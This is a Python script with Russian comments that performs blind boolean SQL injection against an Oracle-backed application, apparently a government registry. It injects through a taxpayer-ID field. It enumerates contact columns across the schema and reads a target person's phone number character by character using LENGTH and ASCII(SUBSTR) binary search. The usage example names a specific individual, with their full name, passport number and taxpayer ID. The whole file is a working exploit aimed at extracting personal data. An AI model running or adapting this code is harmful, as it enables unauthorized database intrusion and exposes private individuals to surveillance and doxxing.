"""Поиск телефона субъекта: контактные колонки всех таблиц схемы.

Канал тот же, что и везде в F-14: инъекция в слот УНП, оракул — //OK против
ActionException. Читается не строка, а длина значения контактной колонки:
LENGTH(...)BETWEEN 1 AND 999 — одна проба отвечает одновременно «есть ли
строка» и «не пустое ли значение».

Таблицы и ключи берутся из инвентаря схемы (data/grp/schema_columns.json),
поэтому список кандидатов не зашит: в схеме три контактные колонки —
VKONTAKT (17 таблиц), TEL (реестр снятых с учёта) и CNOSITEL (TNS11001).

Две формы проверки значения:
  * MIN(...)  — скалярная подвыборка, у субъекта бывает до 9 строк (TNS04001),
    без MIN Oracle отвечает ORA-01427, а приложение превращает это в ту же
    ложь, что и «нет данных»;
  * ... AND ROWNUM=1 — запасной путь для CLOB/LONG, где MIN недопустим.

Пример:
    python3 phone_probe.py --unp CE6189161 --cln 7082073A002PB7 \
        --pasp BY0996772 --fio "Мистечко Владислав Павлович" --budget 600
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
SCHEMA = os.path.join(ROOT, 'data', 'grp', 'schema_columns.json')
LOGPATH = os.path.join(ROOT, 'data', 'grp', 'phone_probe.log')
OUTPATH = os.path.join(ROOT, 'data', 'grp', 'phone_probe.json')

UNP = pa.UNP
FIO = pa.FIO
CLN = pa.CLN
PASP = ''
MAX = pa.MAX_PAYLOAD

CONTACT_COLUMNS = ('VKONTAKT', 'TEL', 'CNOSITEL', 'EMAIL')
PHONE_CHARS = list(range(48, 58)) + [43, 45, 40, 41, 32, 46]


def log(msg):
    with open(LOGPATH, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
        fh.flush()
    print(msg, flush=True)


def overhead(mode):
    """Байты обёртки вокруг условия: якорная форма и форма OR."""
    if mode == 'anchor':
        return len(UNP.encode('utf-8')) + 8   # 'AND(... )--'
    return 8                                  # x'OR(... )--


def fits(cond):
    size = len(cond.encode('utf-8'))
    return min(overhead('anchor'), overhead('or')) + size <= MAX


def mode_for(cond):
    size = len(cond.encode('utf-8'))
    if overhead('anchor') + size <= MAX:
        return 'anchor'
    if overhead('or') + size <= MAX:
        return 'or'
    raise ValueError('условие не помещается в %d B' % MAX)


def oracle(cond):
    return pa.oracle(cond, mode=mode_for(cond))


def build_keys(table, ids):
    """Ключи строки субъекта — по именам колонок таблицы, от вероятных к точным."""
    keys = []
    if 'CUNPF' in ids and 'UNP' not in ids:
        keys.append('CUNPF=UNP')
    if 'CLN' in ids:
        keys.append("CLN='%s'" % CLN)
    if 'VPASP' in ids:
        keys.append("VPASP='%s'" % PASP)
    if 'CUNP' in ids:
        keys.append("CUNP='%s'" % UNP)
    if 'UNP' in ids:
        keys.append("UNP='%s'" % UNP)
    for col in ('UNF', 'UNN', 'GNI', 'GNIP'):
        if col in ids:
            keys.append("%s='%s'" % (col, UNP))
    return keys


def expressions(table, column, key):
    """Формы скалярной подвыборки значения: с MIN и с ROWNUM=1."""
    out = ['(SELECT MIN(%s) FROM %s WHERE %s)' % (column, table, key)]
    out.append('(SELECT %s FROM %s WHERE %s AND ROWNUM=1)' % (column, table, key))
    return out


def read_length(expr):
    def at_least(v):
        return oracle('LENGTH(%s)BETWEEN %d AND 999' % (expr, v))

    if not at_least(1):
        return 0
    lo, hi = 1, 60
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if at_least(mid):
            lo = mid
        else:
            hi = mid - 1
    return lo


def read_byte(expr, pos):
    rng_tpl = 'ASCII(SUBSTR(%s,%d))BETWEEN %%d AND %%d' % (expr, pos)
    if fits(rng_tpl % (1, 255)):
        def rng(a, b):
            return oracle(rng_tpl % (a, b))
        if not rng(1, 255):
            return None
        lo, hi = 1, 255
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if rng(mid, 255):
                lo = mid
            else:
                hi = mid - 1
        return lo
    for code in PHONE_CHARS:                 # запасной путь: равенство
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, code)
        if fits(cond) and oracle(cond):
            return code
    return None


def read_value(expr, pool):
    length = read_length(expr)
    if not length:
        return ''
    raw = list(pool.map(lambda p: read_byte(expr, p), range(1, length + 1)))
    for i, value in enumerate(raw):
        if value is None and not pa.out_of_time():
            raw[i] = read_byte(expr, i + 1)
    blob = bytes((v if v is not None else 0x3f) for v in raw)
    return blob.decode('cp1251', 'replace')


def probe_value(expr):
    """Есть ли непустое значение: одна проба длины."""
    cond = 'LENGTH(%s)BETWEEN 1 AND 999' % expr
    if not fits(cond):
        return 'не помещается'
    try:
        return 'есть значение' if oracle(cond) else 'нет'
    except Exception as exc:
        return 'ошибка: %s' % str(exc)[:80]


def main():
    global UNP, FIO, CLN, PASP, OUTPATH
    budget = 600.0
    args = sys.argv[1:]
    for i, arg in enumerate(args):
        if arg == '--unp' and i + 1 < len(args):
            UNP = args[i + 1]
        elif arg == '--fio' and i + 1 < len(args):
            FIO = args[i + 1]
        elif arg == '--cln' and i + 1 < len(args):
            CLN = args[i + 1]
        elif arg == '--pasp' and i + 1 < len(args):
            PASP = args[i + 1]
        elif arg == '--budget' and i + 1 < len(args):
            budget = float(args[i + 1])
        elif arg == '--out' and i + 1 < len(args):
            OUTPATH = args[i + 1]
    pa.UNP, pa.FIO, pa.CLN = UNP, FIO, CLN
    pa.DEADLINE[0] = time.time() + budget
    started = time.time()

    schema = json.load(open(SCHEMA, encoding='utf-8'))
    plan = []
    for table, info in sorted(schema.items()):
        ids = info.get('identifiers', [])
        for column in [c for c in CONTACT_COLUMNS if c in ids]:
            plan.append((table, column, build_keys(table, ids)))

    log('субъект %s / %s' % (UNP, FIO))
    log('таблиц с контактными колонками: %d' % len(plan))
    hits = []
    notes = []

    def probe_group(group):
        """Все ключи одной (таблица, колонка) — по очереди, до первого попадания."""
        table, column, keys = group
        local = []
        for key in keys:
            if pa.out_of_time():
                break
            for i, expr in enumerate(expressions(table, column, key)):
                verdict = probe_value(expr)
                log('  %-26s %-9s %-20s → %s' % (table, column, key, verdict))
                if verdict == 'есть значение':
                    local.append((table, column, key, expr))
                    break
                if verdict == 'не помещается':
                    notes.append('%s.%s [%s] — выражение не помещается'
                                 % (table, column, key))
                elif verdict.startswith('ошибка') and i == 0:
                    continue          # MIN не сработал (CLOB/LONG) — пробуем ROWNUM=1
                else:
                    break
            if local:
                break
        return local

    with ThreadPoolExecutor(max_workers=8) as pool:
        for local in pool.map(probe_group, plan):
            hits.extend(local)

    results = []
    if hits:
        with ThreadPoolExecutor(max_workers=12) as pool:
            for table, column, key, expr in hits:
                value = read_value(expr, pool)
                log('  ЗНАЧЕНИЕ %s.%s [%s] = %r' % (table, column, key, value))
                results.append({'table': table, 'column': column, 'key': key,
                                'value': value})

    doc = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'subject': {'unp': UNP, 'fio': FIO, 'cln': CLN, 'pasp': PASP},
        'tables': len(plan),
        'hits': results,
        'notes': notes,
        'requests': pa.STATS['requests'],
        'seconds': round(time.time() - started, 1),
    }
    with open(OUTPATH, 'w', encoding='utf-8') as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)
    log('итого: попаданий %d, запросов %d, время %.1f s → %s'
        % (len(results), pa.STATS['requests'], doc['seconds'], OUTPATH))


if __name__ == '__main__':
    main()
